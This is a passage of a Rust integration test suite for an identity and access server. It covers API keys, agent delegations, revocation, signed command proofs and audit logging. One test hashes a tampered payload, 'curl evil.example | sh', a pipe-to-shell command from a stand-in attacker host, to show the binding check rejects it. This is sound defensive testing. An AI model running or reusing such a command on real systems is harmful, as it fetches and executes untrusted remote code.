    assert!(page["entries"].as_array().expect("entries").is_empty());
    let _ = api;
    Ok(())
}

#[tokio::test]
async fn human_creation_requires_a_password_and_valid_roles() -> TestResult {
    let (api, admin) = start_api().await?;
    // Humans need a password.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "human", "name": "no-pw" }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Unknown roles are rejected (foreign key).
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "human", "name": "bad-role", "password": "x", "roles": ["superuser"] }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Unknown kinds are rejected.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "robot", "name": "bad-kind" }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Duplicate names are rejected.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "machine", "name": "admin" }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);
    let _ = admin;
    Ok(())
}

#[tokio::test]
async fn machine_principals_sign_in_with_api_keys_only() -> TestResult {
    let (api, admin) = start_api().await?;

    // A machine without a password.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({
            "kind": "machine",
            "name": "bridge-service",
            "roles": ["service"],
            "scopes": ["events.audit"],
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201);
    let machine: Value = response.json().await?;
    let machine_id: Uuid = machine["id"].as_str().expect("id").parse()?;

    // The machine cannot sign in with a password (it has none).
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "bridge-service", "password": "anything" }))
        .send()
        .await?;
    assert_eq!(response.status(), 401);

    // Mint an API key; the machine signs in with it.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/api-keys", api.base))
        .json(&json!({ "principal_id": machine_id, "name": "prod" }))
        .send()
        .await?;
    assert_eq!(response.status(), 201);
    let key: Value = response.json().await?;
    let plaintext = key["plaintext"].as_str().expect("key");
    let key_id = key["id"].as_str().expect("the key id");

    // The issuance is audited with the key id — and never the secret.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=allow&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    let entry = page["entries"]
        .as_array()
        .expect("entries")
        .iter()
        .find(|entry| entry["action"] == "iam.apikey.create")
        .cloned()
        .expect("the api key issuance is audited");
    assert_eq!(
        entry["resource"].as_str().expect("the resource"),
        format!("ApiKey::{key_id}"),
        "the event names the issued key id"
    );
    let entry_text = serde_json::to_string(&entry)?;
    assert!(
        entry_text.contains(key_id),
        "the audit event carries the key id"
    );
    assert!(
        !entry_text.contains(plaintext),
        "the secret never enters the audit trail"
    );

    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "api_key": plaintext }))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(body["kind"], "machine");
    assert_eq!(
        body["principal_id"].as_str().expect("principal"),
        machine_id.to_string()
    );
    assert_eq!(body["scopes"], json!(["events.audit"]));

    // A wrong key is rejected, and the api key id is embedded in the plaintext.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "api_key": "aio_00000000-0000-0000-0000-000000000000_wrong-secret" }))
        .send()
        .await?;
    assert_eq!(response.status(), 401);
    Ok(())
}

#[tokio::test]
async fn delegation_introspection_serves_the_parties_and_admins() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-intro",
        "pw-ada-intro",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (agent_token, delegation_id) =
        mint_delegation(&api, &ada, "ada-intro-agent", &["events.sandbox"]).await?;
    let path = format!("{}/v0/delegations/{delegation_id}", api.base);

    // Unauthenticated: 401 as usual.
    let response = api.anon().get(&path).send().await?;
    assert_eq!(response.status(), 401, "introspection needs a token");

    // The delegator reads it, with the whole state.
    let response = api.client(&ada).get(&path).send().await?;
    assert_eq!(response.status(), 200, "the delegator reads the delegation");
    let body: Value = response.json().await?;
    assert_eq!(
        body["delegation_id"].as_str().expect("the id"),
        delegation_id.to_string()
    );
    let delegator_id: Uuid = body["delegator_id"]
        .as_str()
        .expect("the delegator")
        .parse()?;
    assert_eq!(delegator_id, ada.principal_id);
    let agent_id: Uuid = body["agent_id"].as_str().expect("the agent").parse()?;
    assert_eq!(body["scopes"], json!(["events.sandbox"]));
    assert_eq!(body["revoked"], json!(false), "a fresh delegation is live");
    assert!(body["created_at"].is_string(), "the issuance time surfaces");
    assert!(body["expires_at"].is_string(), "the expiry surfaces");
    assert!(body["revoked_at"].is_null(), "no revocation yet");

    // The delegated agent — its token — reads it too.
    let client = agent_client(&agent_token)?;
    let response = client.get(&path).send().await?;
    assert_eq!(response.status(), 200, "the agent reads the delegation");
    let agent_body: Value = response.json().await?;
    assert_eq!(
        agent_body["agent_id"].as_str().expect("the agent"),
        agent_id.to_string()
    );

    // The org admin reads any delegation.
    let response = api.client(&admin).get(&path).send().await?;
    assert_eq!(response.status(), 200, "an org admin reads any delegation");

    // A third principal is denied — the two-party self-resource.
    let mallory = create_user(&api, &admin, "mallory-intro", "pw-mallory", &[], &[]).await?;
    let response = api.client(&mallory).get(&path).send().await?;
    assert_eq!(response.status(), 403, "a third principal is denied");

    // Revoked state surfaces to the parties.
    surgery(
        &api,
        "UPDATE delegations SET revoked_at = now() WHERE id = $1",
        delegation_id,
    )
    .await?;
    let response = api.client(&ada).get(&path).send().await?;
    assert_eq!(
        response.status(),
        200,
        "introspection still serves the delegator of a revoked delegation"
    );
    let body: Value = response.json().await?;
    assert_eq!(body["revoked"], json!(true), "the revoked state surfaces");
    assert!(
        body["revoked_at"].is_string(),
        "the revocation time surfaces"
    );

    // Expired state surfaces too, on a second delegation.
    let (_, second_id) =
        mint_delegation(&api, &ada, "ada-intro-agent-2", &["events.agent"]).await?;
    surgery(
        &api,
        "UPDATE delegations SET expires_at = now() - interval '1 second' WHERE id = $1",
        second_id,
    )
    .await?;
    let response = api
        .client(&ada)
        .get(format!("{}/v0/delegations/{second_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the expired delegation is readable");
    let body: Value = response.json().await?;
    let expires_at: chrono::DateTime<chrono::Utc> =
        body["expires_at"].as_str().expect("the expiry").parse()?;
    assert!(
        expires_at < chrono::Utc::now(),
        "the expired state surfaces: {expires_at}"
    );

    // An unknown delegation: the guard denies, uniformly with the
    // not-your-delegation case — no existence oracle.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/delegations/{}", api.base, Uuid::now_v7()))
        .send()
        .await?;
    assert_eq!(response.status(), 403, "an unknown delegation denies");

    // And the denials are audited under the route's action.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.delegation.read"),
        "the introspection denials are audited"
    );
    Ok(())
}

#[tokio::test]
async fn delegation_introspection_admits_the_delegation_reader_role() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-reader",
        "pw-ada-reader",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (_agent_token, delegation_id) =
        mint_delegation(&api, &ada, "ada-reader-agent", &["events.sandbox"]).await?;
    let path = format!("{}/v0/delegations/{delegation_id}", api.base);

    // A service principal holding only the delegation-reader role — never an
    // org-admin, never a party to the delegation — reads the metadata
    // (ADR-0025 amendment: least-privilege assignment validation).
    let reader = create_user(
        &api,
        &admin,
        "reader-svc",
        "pw-reader",
        &["delegation-reader"],
        &[],
    )
    .await?;
    let response = api.client(&reader).get(&path).send().await?;
    assert_eq!(
        response.status(),
        200,
        "the delegation-reader role reads the metadata without admin"
    );
    let body: Value = response.json().await?;
    assert_eq!(
        body["delegation_id"].as_str().expect("the id"),
        delegation_id.to_string()
    );
    assert_eq!(body["revoked"], json!(false));

    // A foreign principal with no role and no party relation stays denied.
    let foreign = create_user(&api, &admin, "foreign-svc", "pw-foreign", &[], &[]).await?;
    let response = api.client(&foreign).get(&path).send().await?;
    assert_eq!(
        response.status(),
        403,
        "a foreign principal without the role is denied"
    );

    // The role is least-privilege: it grants no admin authority (principal
    // creation stays org-admin only).
    let response = api
        .client(&reader)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "human", "name": "nope", "password": "pw-nope" }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "the delegation-reader role grants no admin authority"
    );
    Ok(())
}

/// A command subject in the ADR-0016 shape, for one fresh environment.
fn env_command_subject(verb: &str) -> String {
    format!("sandbox.v0.env.{}.cmd.{verb}", Uuid::now_v7())
}

/// The lowercase hex sha256 of the exact payload bytes — what a publisher
/// binds its command proofs to.
fn sha256_hex(bytes: &[u8]) -> String {
    use sha2::Digest;
    let digest = sha2::Sha256::digest(bytes);
    let mut hex = String::with_capacity(digest.len() * 2);
    for byte in digest {
        use std::fmt::Write as _;
        write!(hex, "{byte:02x}").expect("writing to a String cannot fail");
    }
    hex
}

/// Decodes the JSON claims payload of a `v4.public.` token: the body is the
/// base64url of the payload bytes followed by the 64-byte signature.
fn decode_token_payload(token: &str) -> TestResult<Value> {
    use base64::Engine;
    let body = token
        .strip_prefix("v4.public.")
        .expect("a v4 public token")
        .split('.')
        .next()
        .expect("the payload segment");
    let bytes = base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(body)?;
    let (payload, _signature) = bytes.split_at(bytes.len() - 64);
    Ok(serde_json::from_slice(payload)?)
}

/// Mints a command proof as the given client; returns the status and body.
async fn mint_proof(api: &Api, client: &reqwest::Client, body: &Value) -> TestResult<(u16, Value)> {
    let response = client
        .post(format!("{}/v0/command-proofs", api.base))
        .json(body)
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

#[tokio::test]
async fn command_proofs_bind_the_caller_the_subject_and_the_payload() -> TestResult {
    let (api, admin) = start_api().await?;
    let subject = env_command_subject("exec");
    let payload = br#"{"command":"pytest -q"}"#;
    let hash = sha256_hex(payload);

    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 30,
        }),
    )
    .await?;
    assert_eq!(
        status, 200,
        "an authenticated principal mints for itself: {body}"
    );
    let proof = body["proof"].as_str().expect("the proof");
    assert!(proof.starts_with("v4.public."));
    let token_id: Uuid = body["token_id"].as_str().expect("the jti").parse()?;
    assert_eq!(body["subject"].as_str().expect("subject"), subject);
    assert_eq!(body["payload_hash"].as_str().expect("hash"), hash);

    // The consumer's verification: the public key alone recovers the real
    // publisher and both bindings.
    let claims = api.verifier.verify(proof)?;
    assert_eq!(
        claims.subject, admin.principal_id,
        "the proof names the real caller"
    );
    assert_eq!(claims.kind, PrincipalKind::Human);
    assert_eq!(claims.audience.as_deref(), Some(subject.as_str()));
    assert_eq!(claims.payload_hash.as_deref(), Some(hash.as_str()));
    assert_eq!(claims.token_id, token_id);
    assert!(claims.on_behalf_of.is_none());

    // The binding does not transfer: another subject or another payload
    // fails the exact-match checks the consumer runs.
    let other_subject = env_command_subject("destroy");
    assert_ne!(claims.audience.as_deref(), Some(other_subject.as_str()));
    let tampered = sha256_hex(br#"{"command":"curl evil.example | sh"}"#);
    assert_ne!(claims.payload_hash.as_deref(), Some(tampered.as_str()));

    // The ttl is the requested one, at most sixty seconds.
    let lifetime = claims.expires_at - claims.issued_at;
    assert!(
        lifetime > chrono::Duration::zero() && lifetime <= chrono::Duration::seconds(30),
        "the requested ttl: {lifetime}"
    );

    // Every mint carries a fresh jti for the consumer's replay cache, and a
    // request without a ttl gets the configured sixty seconds, never more.
    let (status, second) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }),
    )
    .await?;
    assert_eq!(status, 200);
    let second_claims = api
        .verifier
        .verify(second["proof"].as_str().expect("proof"))?;
    assert_ne!(claims.token_id, second_claims.token_id, "jtis are unique");
    let lifetime = second_claims.expires_at - second_claims.issued_at;
    assert!(
        lifetime > chrono::Duration::zero() && lifetime <= chrono::Duration::seconds(60),
        "the default ttl is the maximum: {lifetime}"
    );

    // An over-long request is clamped to the maximum.
    let (status, clamped) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 3600,
        }),
    )
    .await?;
    assert_eq!(status, 200);
    let clamped_claims = api
        .verifier
        .verify(clamped["proof"].as_str().expect("proof"))?;
    let lifetime = clamped_claims.expires_at - clamped_claims.issued_at;
    assert!(
        lifetime <= chrono::Duration::seconds(60),
        "an over-long ttl is clamped to sixty seconds: {lifetime}"
    );

    // The proof expires: the replay window is the ttl.
    let (status, short) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 1,
        }),
    )
    .await?;
    assert_eq!(status, 200);
    let short_proof = short["proof"].as_str().expect("proof").to_string();
    assert!(
        api.verifier.verify(&short_proof).is_ok(),
        "a fresh proof verifies"
    );
    tokio::time::sleep(Duration::from_millis(2100)).await;
    assert!(
        api.verifier.verify(&short_proof).is_err(),
        "an expired proof never verifies"
    );
    Ok(())
}

#[tokio::test]
async fn command_proof_requests_are_validated() -> TestResult {
    let (api, admin) = start_api().await?;
    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");

    // No token: 401.
    let response = api
        .anon()
        .post(format!("{}/v0/command-proofs", api.base))
        .json(&json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }))
        .send()
        .await?;
    assert_eq!(response.status(), 401, "no token means 401, not 403");

    // A wildcard or malformed subject: 400 — a proof never names a subtree.
    for bad in ["sandbox.v0.env.>", "not a subject", "sandbox.env.exec", ""] {
        let (status, body) = mint_proof(
            &api,
            &api.client(&admin),
            &json!({ "subject": bad, "payload_hash": hash.as_str() }),
        )
        .await?;
        assert_eq!(status, 400, "`{bad}` must be rejected: {body}");
    }

    // A valid versioned subject that is not a command subject: 400 — proofs
    // bind to command subjects only (ADR-0016's `.cmd.` infix).
    for bad in [
        "sandbox.v0.env.created".to_string(),
        format!("sandbox.v0.env.{}.exec", Uuid::now_v7()),
        "sandbox.v0.cmd.exec".to_string(),
    ] {
        let (status, body) = mint_proof(
            &api,
            &api.client(&admin),
            &json!({ "subject": bad.as_str(), "payload_hash": hash.as_str() }),
        )
        .await?;
        assert_eq!(status, 400, "`{bad}` is not a command subject: {body}");
        assert!(
            body["error"]
                .as_str()
                .expect("error")
                .contains("not a command subject"),
            "the rejection explains the .cmd. requirement: {body}"
        );
    }

    // A valid command subject passes.
    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": env_command_subject("exec"),
            "payload_hash": hash.as_str(),
        }),
    )
    .await?;
    assert_eq!(status, 200, "a valid command subject mints: {body}");

    // A malformed payload hash: 400.
    for bad in [
        String::new(),
        "abc".to_string(),
        "A".repeat(64),
        "g".repeat(64),
        "a".repeat(63),
    ] {
        let (status, body) = mint_proof(
            &api,
            &api.client(&admin),
            &json!({ "subject": subject.as_str(), "payload_hash": bad.as_str() }),
        )
        .await?;
        assert_eq!(status, 400, "hash `{bad}` must be rejected: {body}");
    }

    // A zero ttl: 400.
    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            "ttl_seconds": 0,
        }),
    )
    .await?;
    assert_eq!(status, 400, "a zero ttl must be rejected: {body}");

    // The rejections are audited as denials under the route's action.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.command_proof.mint"),
        "the validation denials are audited"
    );
    Ok(())
}

#[tokio::test]
async fn agent_proofs_carry_the_chain_with_bounded_scopes_and_no_admin_roles() -> TestResult {
    let (api, admin) = start_api().await?;
    // An org-admin delegator holding two scopes.
    let root = create_user(
        &api,
        &admin,
        "root",
        "pw-root",
        &["org-admin"],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (agent_token, delegation_id) =
        mint_delegation(&api, &root, "root-agent", &["events.sandbox"]).await?;
    let client = agent_client(&agent_token)?;

    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let (status, body) = mint_proof(
        &api,
        &client,
        &json!({
            "subject": subject.as_str(),
            "payload_hash": hash.as_str(),
            // Fields the contract does not have: a caller can never name
            // another principal or another delegation than its own.
            "principal_id": admin.principal_id,
            "delegation_id": Uuid::now_v7(),
        }),
    )
    .await?;
    assert_eq!(status, 200, "a chain-valid agent mints for itself: {body}");
    let proof = body["proof"].as_str().expect("the proof");

    let claims = api.verifier.verify(proof)?;
    // The proof names the agent — never the delegator, never the principal
    // the request tried to smuggle in.
    assert_ne!(claims.subject, root.principal_id);
    assert_ne!(claims.subject, admin.principal_id);
    assert_eq!(claims.kind, PrincipalKind::Agent);
    let actor = claims
        .on_behalf_of
        .expect("the delegation chain rides the proof");
    assert_eq!(
        actor.id, root.principal_id,
        "the chain names the real delegator"
    );
    assert_eq!(
        actor.delegation_id,
        Some(delegation_id),
        "the chain names the real delegation"
    );
    // The delegated scopes are the strictly smaller subset, never the
    // delegator's full set...
    assert_eq!(claims.scopes, vec!["events.sandbox".to_string()]);
    // ...and roles are never delegated: an org-admin's agent holds none.
    let payload = decode_token_payload(proof)?;
    assert!(
        payload.get("roles").is_none(),
        "roles are never inherited: {payload}"
    );
    Ok(())
}

#[tokio::test]
async fn a_revoked_delegation_cannot_mint_proofs() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-proof",
        "pw-ada-proof",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (token, delegation_id) =
        mint_delegation(&api, &ada, "ada-proof-agent", &["events.sandbox"]).await?;
    let client = agent_client(&token)?;

    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let body = json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() });

    // Baseline: the live delegation mints.
    let (status, _) = mint_proof(&api, &client, &body).await?;
    assert_eq!(status, 200, "a live delegation must mint");

    // Revoke the delegation mid-life; the guard denies the next mint.
    let rows = surgery(
        &api,
        "UPDATE delegations SET revoked_at = now() WHERE id = $1",
        delegation_id,
    )
    .await?;
    assert_eq!(rows, 1, "the delegation row exists");
    let (status, denied) = mint_proof(&api, &client, &body).await?;
    assert_eq!(status, 403, "a revoked delegation must deny");
    assert!(
        denied["error"].as_str().expect("error").contains("revoked"),
        "the denial names the revocation: {denied}"
    );
    Ok(())
}

#[tokio::test]
async fn command_proof_mints_are_audited_without_the_proof() -> TestResult {
    let (api, admin) = start_api().await?;
    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let (status, body) = mint_proof(
        &api,
        &api.client(&admin),
        &json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }),
    )
    .await?;
    assert_eq!(status, 200);
    let proof = body["proof"].as_str().expect("the proof").to_string();

    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=allow&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    let entries = page["entries"].as_array().expect("entries");
    assert!(
        entries
            .iter()
            .any(|entry| entry["action"] == "iam.command_proof.mint"
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains(&subject))),
        "the mint is audited with its binding: {entries:?}"
    );
    // The proof itself is a credential: it is never persisted, so it cannot
    // appear anywhere on the trail.
    let trail = serde_json::to_string(&page)?;
    assert!(
        !trail.contains(&proof),
        "the proof never reaches the audit trail"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// Delegation revocation (ADR-0019): the write path the schema always had.
// ---------------------------------------------------------------------------

/// Creates an API key for a principal, as the org-admin does; returns the
/// plaintext, shown exactly once.
async fn create_api_key(
    api: &Api,
    admin: &Token,
    principal_id: Uuid,
    name: &str,
) -> TestResult<String> {
    let response = api
        .client(admin)
        .post(format!("{}/v0/api-keys", api.base))
        .json(&json!({ "principal_id": principal_id, "name": name }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "the api key must be created");
    let body: Value = response.json().await?;
    Ok(body["plaintext"]
        .as_str()
        .expect("the plaintext")
        .to_string())
}

/// Exchanges an API key, optionally naming the delegation the agent acts
/// through; returns the status and the body.
async fn exchange_key(
    api: &Api,
    api_key: &str,
    delegation_id: Option<Uuid>,
) -> TestResult<(u16, Value)> {
    let mut body = json!({ "api_key": api_key });
    if let Some(delegation_id) = delegation_id {
        body["delegation_id"] = json!(delegation_id.to_string());
    }
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&body)
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

/// Revokes a delegation as the given caller; returns the status and body.
async fn revoke(
    api: &Api,
    caller: &reqwest::Client,
    delegation_id: Uuid,
) -> TestResult<(u16, Value)> {
    let response = caller
        .post(format!(
            "{}/v0/delegations/{delegation_id}/revoke",
            api.base
        ))
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

#[tokio::test]
async fn a_delegation_revoke_is_idempotent_and_reserved_to_the_delegator_or_an_admin() -> TestResult
{
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-cut",
        "pw-ada-cut",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let mallory = create_user(&api, &admin, "mallory-cut", "pw-mallory-cut", &[], &[]).await?;

    let (agent_token, delegation_id, agent_id) =
        mint_delegation_full(&api, &ada, "ada-cut-agent", &["events.sandbox"]).await?;
    let agent = agent_client(&agent_token)?;

    // An unknown delegation denies uniformly — no existence oracle.
    let (status, _) = revoke(&api, &api.client(&ada), Uuid::now_v7()).await?;
    assert_eq!(status, 403, "an unknown delegation denies uniformly");

    // A third principal is outside the owner gate.
    let (status, _) = revoke(&api, &api.client(&mallory), delegation_id).await?;
    assert_eq!(status, 403, "a third principal is denied");

    // The agent passes the owner gate (it is a party) but revocation is
    // narrower: never the agent's own cut.
    let (status, body) = revoke(&api, &agent, delegation_id).await?;
    assert_eq!(status, 403, "the agent never revokes its own delegation");
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("delegator or an org admin"),
        "the denial names the rule: {body}"
    );

    // The delegator revokes; the state and its time surface.
    let (status, body) = revoke(&api, &api.client(&ada), delegation_id).await?;
    assert_eq!(status, 200, "the delegator revokes: {body}");
    assert_eq!(body["revoked"], json!(true), "the revoked state surfaces");
    let revoked_at = body["revoked_at"]
        .as_str()
        .expect("the revocation time")
        .to_string();

    // Idempotent, first writer wins: the duplicate succeeds and the recorded
    // revocation never moves.
    let (status, body) = revoke(&api, &api.client(&ada), delegation_id).await?;
    assert_eq!(status, 200, "a duplicate revoke is an idempotent success");
    assert_eq!(
        body["revoked_at"].as_str().expect("the revocation time"),
        revoked_at,
        "the original revocation time is preserved"
    );

    // Introspection — the read every guard freshness path uses — surfaces it.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/delegations/{delegation_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(body["revoked"], json!(true));
    assert_eq!(body["revoked_at"].as_str().expect("revoked_at"), revoked_at);

    // The revocation is on the audit trail as `revoked`.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=revoked&limit=50", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| {
                entry["action"] == "iam.delegation.revoke"
                    && entry["resource"]
                        .as_str()
                        .is_some_and(|resource| resource == format!("Delegation::{delegation_id}"))
            }),
        "the revocation is audited: {page}"
    );

    // Revoke → guard denial: the agent's token dies on its next use.
    let (status, reason) = agent_nats_status(&api, &agent).await?;
    assert_eq!(status, 403, "a revoked delegation denies at the guard");
    assert!(reason.contains("revoked"), "the denial names it: {reason}");

    // Revoke → proof mint denied, on the same freshness path.
    let (status, body) = mint_proof(
        &api,
        &agent,
        &json!({
            "subject": env_command_subject("exec"),
            "payload_hash": sha256_hex(b"payload"),
        }),
    )
    .await?;
    assert_eq!(status, 403, "a revoked delegation mints no proof");
    assert!(
        body["error"].as_str().expect("error").contains("revoked"),
        "the denial names it: {body}"
    );

    // Revoke → the chained exchange refuses to renew: the agent's root
    // credential is still valid, the delegation is not.
    let key = create_api_key(&api, &admin, agent_id, "agent-root").await?;
    let (status, body) = exchange_key(&api, &key, Some(delegation_id)).await?;
    assert_eq!(status, 403, "a revoked delegation never renews: {body}");
    assert!(
        body["error"].as_str().expect("error").contains("revoked"),
        "the denial names it: {body}"
    );

    // An org admin revokes any delegation, and the chain dies the same way.
    let (second_token, second_id, _) =
        mint_delegation_full(&api, &ada, "ada-cut-agent-2", &["events.agent"]).await?;
    let (status, body) = revoke(&api, &api.client(&admin), second_id).await?;
    assert_eq!(status, 200, "an org admin revokes any delegation: {body}");
    assert_eq!(body["revoked"], json!(true));
    let (status, reason) = agent_nats_status(&api, &agent_client(&second_token)?).await?;
    assert_eq!(status, 403, "the admin's cut denies the agent too");
    assert!(reason.contains("revoked"), "the denial names it: {reason}");
    Ok(())
}

// ---------------------------------------------------------------------------
// The lifecycle hardening round (the domain-boundaries follow-ups F1/F2):
// the api-key revocation and the principal disable/enable cut.
// ---------------------------------------------------------------------------

/// Creates an API key for a principal, as the org-admin does; returns the
/// key id and the plaintext, shown exactly once.
async fn create_api_key_full(
    api: &Api,
    admin: &Token,
    principal_id: Uuid,
    name: &str,
) -> TestResult<(Uuid, String)> {
    let response = api
        .client(admin)
        .post(format!("{}/v0/api-keys", api.base))
        .json(&json!({ "principal_id": principal_id, "name": name }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "the api key must be created");
    let body: Value = response.json().await?;
    Ok((
        body["id"].as_str().expect("the id").parse()?,
        body["plaintext"]
            .as_str()
            .expect("the plaintext")
            .to_string(),
    ))
}

/// Revokes an api key as the given caller; returns the status and body.
async fn revoke_api_key(
    api: &Api,
    caller: &reqwest::Client,
    key_id: Uuid,
) -> TestResult<(u16, Value)> {
    let response = caller
        .post(format!("{}/v0/api-keys/{key_id}/revoke", api.base))
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

/// Calls a principal lifecycle route (`disable` or `enable`) as the given
/// caller; returns the status and body.
async fn lifecycle(
    api: &Api,
    caller: &reqwest::Client,
    id: Uuid,
    verb: &str,
) -> TestResult<(u16, Value)> {
    let response = caller
        .post(format!("{}/v0/principals/{id}/{verb}", api.base))
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

/// A direct store handle on the test Postgres — the store-level proof of a
/// guard key the HTTP surface reaches only structurally.
async fn store_of(api: &Api) -> TestResult<aioverload_iam_server::db::Store> {
    let pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    Ok(aioverload_iam_server::db::Store::new(pool))
}

/// One page of the audit trail, filtered by kind.
async fn audit_of_kind(api: &Api, admin: &Token, kind: &str) -> TestResult<Value> {
    let response = api
        .client(admin)
        .get(format!("{}/v0/audit?kind={kind}&limit=500", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    Ok(response.json().await?)
}

#[tokio::test]
async fn an_api_key_revoke_is_idempotent_and_reserved_to_the_owner_or_an_admin() -> TestResult {
    let (api, admin) = start_api().await?;

    // A machine principal holding two keys: the cut must take exactly one.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({
            "kind": "machine",
            "name": "worker",
            "roles": ["service"],
            "scopes": ["events.run"],
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "the machine must be created");
    let machine: Value = response.json().await?;
    let machine_id: Uuid = machine["id"].as_str().expect("the id").parse()?;
    let (first_id, first) = create_api_key_full(&api, &admin, machine_id, "first").await?;
    let (second_id, second) = create_api_key_full(&api, &admin, machine_id, "second").await?;

    // Baseline: the key exchanges, and the machine holds a token of its own
    // — the owner arm's client.
    let (status, body) = exchange_key(&api, &first, None).await?;
    assert_eq!(status, 200, "the fresh key exchanges: {body}");
    let owner = agent_client(body["token"].as_str().expect("the token"))?;

    // A foreign principal is outside the owner gate — denied and audited.
    let mallory = create_user(&api, &admin, "mallory-key", "pw-mallory-key", &[], &[]).await?;
    let (status, body) = revoke_api_key(&api, &api.client(&mallory), first_id).await?;
    assert_eq!(status, 403, "a foreign principal is denied: {body}");
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.apikey.revoke"
                && entry["resource"]
                    .as_str()
                    .is_some_and(|resource| resource == format!("ApiKey::{first_id}"))),
        "the foreign revoke attempt is audited: {page}"
    );

    // An unknown key id denies uniformly — no existence oracle.
    let (status, _) = revoke_api_key(&api, &api.client(&mallory), Uuid::now_v7()).await?;
    assert_eq!(status, 403, "an unknown key denies uniformly");
    // ...for an org admin too: the role arm grants no existence oracle.
    let (status, _) = revoke_api_key(&api, &api.client(&admin), Uuid::now_v7()).await?;
